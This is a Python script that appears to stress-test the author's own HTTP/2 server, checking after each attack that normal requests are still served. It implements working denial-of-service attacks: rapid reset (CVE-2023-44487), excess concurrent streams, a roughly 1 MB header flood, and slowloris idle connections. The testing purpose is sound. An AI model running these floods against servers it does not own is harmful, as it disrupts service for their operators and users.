"""HTTP/2 abuse against bench/h2/server.fg (run in a container: pip install h2).

    python3 abuse.py host port

1. rapid reset (CVE-2023-44487): open streams and cancel them at once, as fast as possible;
2. many concurrent streams on one connection (beyond SETTINGS_MAX_CONCURRENT_STREAMS);
3. a huge header block (CONTINUATION flood style, bounded);
4. many connections that never send a request (slowloris).
After each, a normal request must still be answered, and quickly.
"""
import socket, ssl, sys, time
import h2.connection, h2.config, h2.events, h2.exceptions

host, port = sys.argv[1], int(sys.argv[2])

def connect():
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    ctx.set_alpn_protocols(["h2"])
    s = ctx.wrap_socket(socket.create_connection((host, port), timeout=10), server_hostname=host)
    assert s.selected_alpn_protocol() == "h2", s.selected_alpn_protocol()
    c = h2.connection.H2Connection(h2.config.H2Configuration(client_side=True, header_encoding="utf-8"))
    c.initiate_connection()
    s.sendall(c.data_to_send())
    return s, c

def headers(path="/"):
    return [(":method", "GET"), (":path", path), (":authority", host), (":scheme", "https")]

def probe():
    """One normal request on a new connection: status and milliseconds."""
    t = time.monotonic()
    s, c = connect()
    sid = c.get_next_available_stream_id()
    c.send_headers(sid, headers(), end_stream=True)
    s.sendall(c.data_to_send())
    status = None
    while True:
        data = s.recv(65536)
        if not data:
            break
        for e in c.receive_data(data):
            if isinstance(e, h2.events.ResponseReceived):
                status = dict(e.headers)[":status"]
            if isinstance(e, h2.events.StreamEnded):
                s.close()
                return status, int((time.monotonic() - t) * 1000)
        s.sendall(c.data_to_send())
    return status, int((time.monotonic() - t) * 1000)

def rapid_reset(n=20000):
    s, c = connect()
    sent = 0
    goaway = None
    t = time.monotonic()
    try:
        for i in range(n):
            sid = c.get_next_available_stream_id()
            c.send_headers(sid, headers(), end_stream=True)
            c.reset_stream(sid)
            sent += 1
            if i % 200 == 0:
                s.sendall(c.data_to_send())
                s.setblocking(False)
                try:
                    data = s.recv(65536)
                    if data == b"":
                        goaway = goaway or "closed"
                        break
                    for e in c.receive_data(data):
                        if isinstance(e, h2.events.ConnectionTerminated):
                            goaway = f"GOAWAY {e.error_code}"
                except (BlockingIOError, ssl.SSLWantReadError):
                    pass
                finally:
                    s.setblocking(True)
                if goaway:
                    break
        s.sendall(c.data_to_send())
    except (OSError, h2.exceptions.ProtocolError) as e:
        goaway = goaway or f"closed ({type(e).__name__})"
    s.close()
    return f"{sent} streams opened and reset in {int((time.monotonic() - t) * 1000)} ms; server: {goaway or 'kept the connection'}"

def many_streams(n=1000):
    s, c = connect()
    opened, done, refused = 0, 0, 0
    for i in range(n):
        try:
            sid = c.get_next_available_stream_id()
            c.send_headers(sid, headers(), end_stream=True)
            opened += 1
        except h2.exceptions.TooManyStreamsError:
            break
    s.sendall(c.data_to_send())
    s.settimeout(10)
    try:
        while done + refused < opened:
            data = s.recv(65536)
            if not data:
                break
            for e in c.receive_data(data):
                if isinstance(e, h2.events.StreamEnded):
                    done += 1
                if isinstance(e, h2.events.StreamReset):
                    refused += 1
            s.sendall(c.data_to_send())
    except socket.timeout:
        pass
    limit = c.remote_settings.max_concurrent_streams
    s.close()
    return f"server allows {limit} concurrent streams; opened {opened}, answered {done}, reset {refused}"

def huge_headers():
    s, c = connect()
    sid = c.get_next_available_stream_id()
    h = headers() + [(f"x-pad-{i}", "a" * 4000) for i in range(256)]   # ~1 MB of headers
    try:
        c.send_headers(sid, h, end_stream=True)
        s.sendall(c.data_to_send())
        s.settimeout(10)
        while True:
            data = s.recv(65536)
            if not data:
                return "connection closed by the server"
            for e in c.receive_data(data):
                if isinstance(e, h2.events.ResponseReceived):
                    return f"answered {dict(e.headers)[':status']}"
                if isinstance(e, (h2.events.StreamReset, h2.events.ConnectionTerminated)):
                    return f"refused ({type(e).__name__} {getattr(e, 'error_code', '')})"
            s.sendall(c.data_to_send())
    except (OSError, h2.exceptions.ProtocolError) as e:
        return f"refused ({type(e).__name__})"

def idle_connections(n=500):
    socks = []
    for i in range(n):
        try:
            socks.append(socket.create_connection((host, port), timeout=5))
        except OSError as e:
            return f"opened {i} idle connections, then {e}", socks
    return f"{n} idle TCP connections open", socks

only = sys.argv[3:]   # names to run (rapid many huge idle probe); all by default
print("baseline", probe())
for name, f in [("rapid reset", rapid_reset), ("many streams", many_streams), ("huge headers", huge_headers)]:
    if only and name.split()[0] not in only:
        continue
    print(name + ":", f())
    print("  then a normal request:", probe())
if not only or "idle" in only:
    msg, socks = idle_connections()
    print("slowloris:", msg)
    print("  meanwhile a normal request:", probe())
    for s in socks:
        s.close()
if "probe" in only:
    for i in range(300):
        probe()
print("after all:", probe())
